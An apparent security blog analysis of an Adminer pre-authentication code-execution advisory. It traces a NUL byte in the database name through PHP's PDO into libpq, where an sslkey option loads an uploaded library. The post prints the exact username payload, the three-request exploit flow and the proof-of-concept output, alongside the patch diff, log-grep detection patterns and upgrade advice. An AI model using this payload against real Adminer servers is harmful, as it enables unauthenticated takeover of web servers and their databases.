---
title: "Open the login page, run code on the server: Adminer's pre-auth RCE is a NUL byte in ?db="
subtitle: "GHSA-ppcf-545x-q33p (CVSS 9.8, CWE-88 and CWE-158, no CVE yet): Adminer connects to a visitor-named server before checking the login, the PDO PostgreSQL driver lets a NUL byte through the database name, PHP truncates the DSN there, and the username becomes libpq options. One of them is sslkey=/proc/self/fd/N, which OpenSSL loads as an engine library sent in the same request. Fixed in 6.3.4 by three lines in the shared PDO layer. The official Docker image's latest tag is still 6.3.2."
canonical_url: "https://dohyeontech.github.io/posts/adminer-preauth-rce-pdo-pgsql-nul-byte-ghsa-ppcf-545x-q33p/"
cover_image: "https://dohyeontech.github.io/assets/images/thumb_adminer_nul_byte_rce_en.png"
tags: [security, vulnerability, docker, postgres]
source_ko: "https://dohyeontech.github.io/posts/adminer-preauth-rce-pdo-pgsql-nul-byte-ghsa-ppcf-545x-q33p/"
---

*This is the English adaptation of the original Korean analysis at [dohyeontech.github.io](https://dohyeontech.github.io/posts/adminer-preauth-rce-pdo-pgsql-nul-byte-ghsa-ppcf-545x-q33p/).*

## Anyone who can open the login page can run code on the server

At 19:14 KST on 25 December (10:14 UTC), Adminer 6.3.4 shipped. The GitHub advisory published the same day, **GHSA-ppcf-545x-q33p**, has a title that is the whole attack model: "Anyone who can open the login page can run code on the server (PDO PostgreSQL, NUL byte in db)". A visitor without an account runs code on the web server as long as they can reach the login page. Severity is Critical, CVSS 3.1 **9.8** (`CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`), classified CWE-88 (argument delimiter injection) and CWE-158 (NUL byte neutralisation). As of the morning of 26 December there is **no CVE ID**: the advisory says "No known CVE", the Packagist advisory `PKSA-spqx-vywz-bqz9` has an empty CVE field, and an NVD keyword search returns nothing for it.

Adminer is the single-file PHP database manager that turns up in internal networks, DMZs and dev boxes because dropping one `adminer.php` into a web root gives you MySQL, PostgreSQL, MSSQL and SQLite in a browser. The official Docker image has passed 100 million pulls on Docker Hub (the figure The Hacker News cites from Docker Hub; downloads, not running copies). The advisory is blunt that the image is affected "as published". Where the preconditions hold, the result is code execution as the web server's user. In the Docker image that user owns the web root, so the advisory's impact paragraph spells out the follow-on: the attacker can change Adminer itself, collect the database logins of everyone who uses it, and reach the databases on its network. Escaping the container to the host was not demonstrated (THN).

The advisory carries a complete, working Docker proof of concept, credited to `thecasual`. It says it was tested on 6.3.3, the newest release and the head of `main`. No exploitation of real installations had been publicly reported at publication time (THN says the same). The weight is elsewhere: Adminer's old SSRF, CVE-2021-21311, has sat in CISA's KEV catalog since September 2025, and THN, citing the project's advisory record, notes an unauthenticated code execution through the MSSQL driver in July and two pre-auth SSRF bugs in the Elasticsearch and ClickHouse drivers in September. This advisory reuses the July MSSQL severity vector verbatim.

| Time (KST) | Event |
| :--- | :--- |
| 2026-11-21 02:04 | 6.3.1. NUL check added to the `pgsql` extension variant (commit `6d8beb11eb`, a crash fix by its message) |
| 2026-12-04 | 6.3.2 released — the version Docker's `latest` points at today |
| 2026-12-18 | 6.3.3 released — newest affected version, the one the PoC tested |
| 2026-12-21 11:49 | Docker Hub re-pushes `latest`, `6`, `6.3.2` for adminer. Still 6.3.2 |
| 2026-12-24 22:00 | Fix commit `70adce6813` — refuse NUL in `PdoDb::dsn()` |
| 2026-12-25 18:07 | Fix commit `74e5d5c033` for GHSA-g58q-jvwr-x3pg (Import), same release |
| 2026-12-25 19:14 | 6.3.4 release commit `8955449ff4`; GitHub release published 19:15 |
| 2026-12-25 | GitHub advisory GHSA-ppcf-545x-q33p published |
| 2026-12-26 00:53 | The Hacker News reports |
| 2026-12-26 09:08 | Check: Docker Hub `latest`, `6`, `6.3.2` all → 6.3.2; no 6.3.4 tag |

Both of the usual ways to pick up the fix are still empty, which is the practical point of this one. If you deploy the PHP file, the GitHub release v6.3.4 has `adminer-6.3.4.php`, 595,805 bytes, sha256 `97c850d110c9b3207ccdea5f83c6314f2e4faacff2607e9d9d143ac89a826b70`. Docker users do not get there with `docker pull`. At 09:08 KST on 26 December the Docker Hub tags `latest`, `6` and `6.3.2` all point at 6.3.2, pushed 02:48–02:49 UTC on 21 December, and `docker-library/official-images` still pins `library/adminer` to `GitCommit 272d10ed…` with `ADMINER_VERSION=6.3.2` in the Dockerfile. THN notes the tags were pushed last week, before the fix existed. There is no 6.3.4 tag on Docker Hub at that time.

## Connect before login: the invariant breaks at auth.inc.php:252

The chain passes through three places in the PHP code and three in C libraries. In order, each step shows where an assumption gives way.

### 1) A connection to a visitor-named server, before any credential check

Adminer starts each request in `adminer/include/auth.inc.php`. When a login form arrives, lines 249–252 **connect to the database first**, using the server, username and password the visitor supplied.

```php
// adminer/include/auth.inc.php:249-252 (v6.3.3)
if (isset($_GET["username"]) && is_string(get_password())) {
	check_invalid_login($permanent);
	$credentials = adminer()->credentials();       // [SERVER, $_GET["username"], get_password()]
	$connection = Driver::connect($credentials[0], $credentials[1], $credentials[2]);
```

The call that decides whether the credentials are valid, `adminer()->login(...)`, is on line 263, after the connection has happened. Server (`?pgsql=`), username (`?username=`) and database name (`?db=`) come from the request query; the password comes from the session's `pwds` value via `get_password()`. That is why the advisory says "the password rule does not help, because it is checked after the connection." A long, complex password cannot stop what happens before it is ever looked at.

`Driver::connect()` (`adminer/include/driver.inc.php:73-95`) parses the server string with `parse_server()` to pull out host and port, then hands them to the driver class's `attach()`. Host and port are the visitor's to choose. The advisory's PoC stands up a fake PostgreSQL server in an attacker container on port 15432 that reads eight bytes and answers with a single `S`.

### 2) `?ext=pdo` picks the PDO variant, and the 6.3.1 NUL check is not on that path

`adminer/drivers/pgsql.inc.php` chooses its class by which PostgreSQL extension PHP has loaded.

```php
// adminer/drivers/pgsql.inc.php:9-10, 167-168 (v6.3.3)
if (extension_loaded("pgsql") && $_GET["ext"] != "pdo") {
	class PgsqlDb extends SqlDb {
...
} elseif (extension_loaded("pdo_pgsql")) {
	class PgsqlDb extends PdoDb {
```

Even with the `pgsql` extension present, appending `?ext=pdo` drops into the `elseif` branch and selects the PDO variant (subclass of `PdoDb`). The `pgsql` extension variant received a NUL check in 6.3.1; the other class did not.

```php
// adminer/drivers/pgsql.inc.php:24-26 (v6.3.3, pgsql extension variant) — added by 6.3.1, commit 6d8beb11eb
if (strpos($this->string . $db, "\0") !== false) {
	return lang('Invalid credentials.'); // pg_connect() throws ValueError, the password decrypted by a wrong adminer_key cookie may contain NUL
}
```

The commit message is "PostgreSQL: Don't crash on NUL in the password or the database name (PHP 8.5.13)". The 6.3.1 change was a **crash fix, not a security patch**: `pg_connect()` throws a ValueError on NUL, so the check went in, and only inside the `attach()` of the class that uses the `pgsql` extension. The same line is absent from the other variant.

```php
// adminer/drivers/pgsql.inc.php:173-187 (v6.3.3, PDO variant attach())
function attach(array $server, string $username, #[\SensitiveParameter] string $password): string {
	$db = adminer()->database();
	$port = $server["port"];
	$host = ($server["host"] ?: $server["socket"]);
	$this->string = "pgsql:host='$host'" . ($port ? " port=$port" : "") . " client_encoding=utf8";
	$ssl = adminer()->connectSsl();
	if (isset($ssl["mode"])) {
		$this->string .= " sslmode=$ssl[mode]";
	}
	$this->username = $username;
	$this->password = $password;
	$this->database = ($db != "" ? $db : "postgres");
	return $this->dsn("$this->string dbname='" . addcslashes($this->database, "'\\") . "'", $username, $password);
}
```

The database name is escaped with `addcslashes($this->database, "'\\")` — single quote and backslash only — and placed inside `dbname='…'`. NUL (`\0`) is not in the escape set. `PdoDb::dsn()` (`adminer/include/pdo.inc.php:14-24`) passes that DSN string straight to `new $class($dsn, $username, $password, $options)`. Up to here, Adminer's assumption holds: the database name is a literal inside quotes.

### 3) A NUL in a PHP string becomes a C string length

`pdo_dbh.c` measures the part of the DSN after the driver prefix (`pgsql:`) with a C standard function.

```c
/* ext/pdo/pdo_dbh.c:462-463 (php-src php-8.6.1) */
dbh->data_source_len = strlen(colon + 1);
dbh->data_source = (const char*)pestrdup(colon + 1, is_persistent);
```

`strlen()` stops at the first NUL byte. In a PHP string a NUL is ordinary data; past this line it becomes the end of a C string. **The closing quote of Adminer's `dbname='a\0'`, and everything after it, is dropped from the length.** This is exactly where the invariant breaks. Quoting a value and assuming it holds only data does not survive one NUL byte.

Then `ext/pdo_pgsql/pgsql_driver.c:1534-1547` appends to the DSN.

```c
/* ext/pdo_pgsql/pgsql_driver.c:1534-1546 (php-src php-8.6.1) */
smart_str_appendl(&conn_str, dbh->data_source, dbh->data_source_len);
smart_str_append_printf(&conn_str, " connect_timeout=" ZEND_LONG_FMT, connect_timeout);
if (tmp_user) {
	smart_str_append_printf(&conn_str, " user='%pS'", tmp_user);
}
if (tmp_pass) {
	smart_str_append_printf(&conn_str, " password='%pS'", tmp_pass);
}
H->server = PQconnectdb(ZSTR_VAL(conn_str.s));
```

The resulting conninfo string looks like this (spacing and quotes as sent in the actual request).

```text
host='attacker' port=15432 client_encoding=utf8 dbname='a connect_timeout=30 user=' sslmode=require sslcert=/etc/ssl/certs/ca-certificates.crt sslkey=/proc/self/fd/6:k application_name=z' password='x'
```

`dbname='a connect_timeout=30 user='` closes as **one value**, and from the next quote onward libpq parses key=value tokens. What the visitor typed as a username has become libpq connection options. The guard that only checks whether `user=` or `password=` is already in the DSN (`!strstr(dbh->data_source, "user=")`, lines 1531–1532) does not stop this: the real credentials are left as a single `password='x'`.

### 4) libpq opens an engine and OpenSSL reads that path as a shared library

libpq treats an `sslkey` containing a colon (not as the second character) as an `engine:key` pair.

```c
/* src/interfaces/libpq/fe-secure-openssl.c:1160-1177 (postgres REL_19_0) */
/* Colon, but not in second character, treat as engine:key */
engine_colon = strchr(engine_str, ':');
*engine_colon = '\0';	/* engine_str now has engine name */
engine_colon++;		/* engine_colon now has key name */
conn->engine = ENGINE_by_id(engine_str);
```

In `sslkey=/proc/self/fd/6:k` the part before the colon is `/proc/self/fd/6`. The advisory states that OpenSSL loads a name starting with `/` as a shared library, and its constructor runs. That is code execution traced back to a single "database name" variable. Where does the file come from? **The body of the same request.** PHP keeps a request body over 16 KB in an open temporary file, so `/proc/self/fd/<number>` points at the visitor's upload held by this very PHP process. The advisory gives the numbers it saw: 6 under `php -S` in the official image, 5 under php-fpm, 11 under Apache — "the same every time". A wrong guess returns a different error, so it can be narrowed down inside the login failure limit (30 attempts per IP per 30 minutes — `auth.inc.php:38,58`).

Four preconditions: the `pdo_pgsql` driver, an outbound connection from the web server to a host the attacker controls, a temporary directory not mounted `noexec`, and OpenSSL 3.x with engine support. An organisation that only uses MySQL is still in scope if the PostgreSQL driver sits in the same PHP runtime (THN). Both official 6.x Docker builds install `pdo_pgsql` (THN; `6/Dockerfile` line 28).

## Exploit: three requests and one library

The advisory's `poc.sh` reproduces the whole thing on a private Docker network. ① `GET /` to read the login form's CSRF `token`. ② POST the login form so the password lands in the session (this request's DSN is well-formed and executes nothing). ③ POST to `?pgsql=<attacker>:15432&username=<options>&db=a%00` with a 64 KB-plus `.so` as the body. On the third request `auth.inc.php:252` attempts the connection; the DSN truncation, the libpq options, `ENGINE_by_id("/proc/self/fd/6")` and the uploaded library's constructor follow in that order.

The username value the PoC sends:

```text
sslmode=require sslcert=/etc/ssl/certs/ca-certificates.crt sslkey=/proc/self/fd/6:k application_name=z
```

The library it uploads is a constructor calling `system("id > /tmp/visitor-was-here")` padded with 64 KB, built with `gcc -shared -fPIC -nostdlib`. The output:

```text
without the NUL byte:
  Adminer: SSL error: unexpected eof while reading
nothing ran
with the NUL byte:
  Adminer: could not load SSL engine "/proc/self/fd/6": could not bind to the requested symbol name
uid=100(adminer) gid=101(adminer) groups=101(adminer),101(adminer)
REPRODUCED
```

The `could not load SSL engine ... could not bind to the requested symbol name` error appears, and `id` has already run: the constructor fires the moment the library is opened. The advisory says this was shown on the official images 6.3.3, 6.3.2, 5.4.2 and 5.0.6, and on Debian 13 with Apache mod_php and with nginx and php-fpm (6.3.3). **This article did not run the PoC.** The output above is quoted from the advisory.

The first clue for a defender is the access log. The advisory says "an attack shows in the access log as `db=...%00` with `sslkey` in `username`". The query string will be URL-encoded, so look for both pieces together.

```bash
# nginx/Apache access log: a NUL in the db parameter and sslkey in the username
grep -E 'db=[^& ]*%00' /var/log/nginx/access.log | grep -i 'sslkey'
# also look for ?ext=pdo choosing the PDO variant and unknown outbound connections
grep -i 'ext=pdo' /var/log/nginx/access.log | head
```

The `login-ip` plugin does not stop it: the advisory states the code still ran with only 127.0.0.1 allowed, tested on the `adminer:6.3.2` image. If compromise is suspected, do not stop at logs: compare the web root's `adminer.php` against a known-good copy, because the outcome of this bug is web-root-owner code execution.

## The patch: three lines in the shared PDO layer, and a Docker tag still on 6.3.2

Fix commit `70adce6813` (24 December, 13:00:11 UTC) adds three lines to `PdoDb::dsn()` in `adminer/include/pdo.inc.php`.

```diff
 		function dsn(string $dsn, string $username, string $password, array $options = array(), string $class = 'PDO'): string {
+			if (strpos($dsn, "\0") !== false) {
+				return lang('Invalid credentials.'); // PDO cuts the DSN at NUL, the username appended by PDO_PgSQL would be then parsed as connection options
+			}
 			$options[\PDO::ATTR_ERRMODE] = \PDO::ERRMODE_SILENT;
```

Where it was fixed says as much as the fix. Rather than patching the escaping in `PgsqlDb::attach()`, the maintainer rejects NUL at the entrance to `dsn()`, shared by every PDO driver. The advisory says this "covers every PDO driver". The function returns `Invalid credentials.` before `new PDO` runs, so libpq is never reached. The check 6.3.1 added only to the `pgsql` extension variant to stop a `pg_connect()` crash now lives in the common PDO layer.

The release commit `8955449ff4` (25 December, 10:14:29 UTC) opens `CHANGELOG.md` with "## Adminer 6.3.4 (released 2026-12-25)", and one of its three entries is "PostgreSQL PDO: Disallow NUL in the database name (GHSA-ppcf-545x-q33p)". The same 6.3.4 closes a second advisory, **GHSA-g58q-jvwr-x3pg** — "Importing a dump can run text from a table row as SQL of the administrator (MySQL, MariaDB)": affected 4.8.1–6.3.3, fixed in 6.3.4, commit `74e5d5c033`, Packagist `PKSA-tfnf-d33n-7fz7`, also with no CVE. One release on 25 December closed two advisories, and both are tracked by GHSA ID only.

Upgrade paths, by deployment shape:

| Shape | What to do now (26 Dec 09:08 KST) | Note |
| :--- | :--- | :--- |
| Single PHP file | Replace with `adminer-6.3.4.php` from the GitHub release, verify sha256 | Old copies left under other names (`adminer-*.php`); 5.x is also in range, with no fixed 5.x release at publication time (THN) |
| Official Docker image | `latest`, `6`, `6.3.2` are all 6.3.2; pulling is pointless until a 6.3.4 tag appears | Swap the container's `adminer.php` for the 6.3.4 file, or after the rebuild `docker pull` and **recreate** the container |
| Interim mitigation | HTTP authentication in front of Adminer, or refuse requests whose query string carries `%00` | Marked "not tested" by the advisory. The `login-ip` plugin does not stop it (tested) |

The version inside a Docker container can be read from the `VERSION` string baked into the single-file build. The 6.3.4 release file contains `VERSION="6.3.4"`.

```bash
# version inside the container
docker exec <container> sh -c 'grep -o "VERSION=\"[0-9.]*\"" /var/www/html/adminer.php | head -1'
# verify the release file checksum (Linux)
echo "97c850d110c9b3207ccdea5f83c6314f2e4faacff2607e9d9d143ac89a826b70  adminer-6.3.4.php" | sha256sum -c -
```

When the image is rebuilt for 6.3.4, do not stop at `docker pull`: recreate the container. THN notes that at its check the tag listing and the official build manifest still mapped `latest` to 6.3.2. If you replace the file in place, confirm the web root (`/var/www/html`) is still owned by the `adminer` user; the official 6.x image runs as `USER adminer`.

If the login page was reachable from outside, the patch is only the first step. As the advisory stresses, that account can write the web root, and a patch does not undo tampering that already happened. Compare the deployed file with a known-good copy and rotate the passwords of database logins created or used during that window. Closing the second advisory from the same release (Import, MySQL/MariaDB) also requires going to 6.3.4 anyway.

## What remains unconfirmed

- **There is no CVE ID.** GHSA-ppcf-545x-q33p says "No known CVE", the CVE field of Packagist `PKSA-spqx-vywz-bqz9` is empty, and the NVD keyword search on 26 December shows nothing for it. The CISA KEV catalog at that time is still version `2026.12.23`, 1,867 entries; without a CVE this item cannot be listed there in the current setup. (The old SSRF CVE-2021-21311 was added in September 2025.)
- No exploitation of real installations has been publicly reported. The working PoC in the advisory lowers the bar.
- When the official Docker image will be rebuilt for 6.3.4 is not confirmed. At 09:08 KST on 26 December, `latest`, `6` and `6.3.2` are 6.3.2 (pushed 2026-12-21 02:48–02:49 UTC, `latest` digest `sha256:4a422b3bb2b5…`).
- No fixed 5.x release had been listed at publication time (THN). The PoC also reproduced on the 5.4.2 and 5.0.6 images.
- Escape from the container to the host was not demonstrated (THN). The confirmed impact is web-server-user code execution.
- Both interim mitigations (HTTP auth in front, rejecting `%00` requests) are marked "not tested" in the advisory. That `login-ip` fails to stop it, by contrast, was tested.
- "More than 100 million pulls" is THN's figure from Docker Hub and counts downloads. The July MSSQL driver pre-auth code execution and the September Elasticsearch and ClickHouse pre-auth SSRF pair are THN's reading of the project's advisory record.
- This article did not run the PoC. It is based on the GHSA advisory, Adminer v6.3.3 and v6.3.4 sources and commit diffs, the php-src and PostgreSQL lines, the Docker Hub API, `docker-library/official-images` and the release file.
- The THN timestamp in the table was converted from the RSS `+0530` offset to UTC and then to KST (00:53 KST on 26 December).

*Sources: [GitHub Security Advisory — GHSA-ppcf-545x-q33p](https://github.com/vrana/adminer/security/advisories/GHSA-ppcf-545x-q33p) · [GitHub Security Advisory — GHSA-g58q-jvwr-x3pg](https://github.com/vrana/adminer/security/advisories/GHSA-g58q-jvwr-x3pg) · [Adminer v6.3.4 release](https://github.com/vrana/adminer/releases/tag/v6.3.4) · [Fix commit 70adce6813](https://github.com/vrana/adminer/commit/70adce6813806c20c6e2b73f64e0745c8e27cc9a) · [6.3.1 commit 6d8beb11eb](https://github.com/vrana/adminer/commit/6d8beb11eb) · [auth.inc.php v6.3.3](https://github.com/vrana/adminer/blob/v6.3.3/adminer/include/auth.inc.php#L248-L253) · [pgsql.inc.php v6.3.3](https://github.com/vrana/adminer/blob/v6.3.3/adminer/drivers/pgsql.inc.php#L173-L187) · [pdo.inc.php v6.3.3](https://github.com/vrana/adminer/blob/v6.3.3/adminer/include/pdo.inc.php#L14-L24) · [php-src pdo_dbh.c#L462](https://github.com/php/php-src/blob/php-8.6.1/ext/pdo/pdo_dbh.c#L462-L463) · [php-src pgsql_driver.c#L1534](https://github.com/php/php-src/blob/php-8.6.1/ext/pdo_pgsql/pgsql_driver.c#L1534-L1547) · [postgres fe-secure-openssl.c#L1147](https://github.com/postgres/postgres/blob/REL_19_0/src/interfaces/libpq/fe-secure-openssl.c#L1147-L1177) · [Docker Hub adminer tags](https://hub.docker.com/_/adminer/tags) · [docker-library/official-images library/adminer](https://github.com/docker-library/official-images/blob/master/library/adminer) · [Packagist vrana/adminer advisories](https://packagist.org/packages/vrana/adminer/advisories) · [The Hacker News — Adminer Fixes Critical Pre-Auth RCE Flaw, But Official Docker Image Still Ships Vulnerable Version](https://thehackernews.com/2026/12/adminer-fixes-critical-pre-auth-rce.html) · [CISA KEV Catalog 2026.12.23](https://www.cisa.gov/sites/default/files/feeds/known_exploited_vulnerabilities.json)*

*Originally published in Korean at [dohyeontech.github.io](https://dohyeontech.github.io/posts/adminer-preauth-rce-pdo-pgsql-nul-byte-ghsa-ppcf-545x-q33p/).*
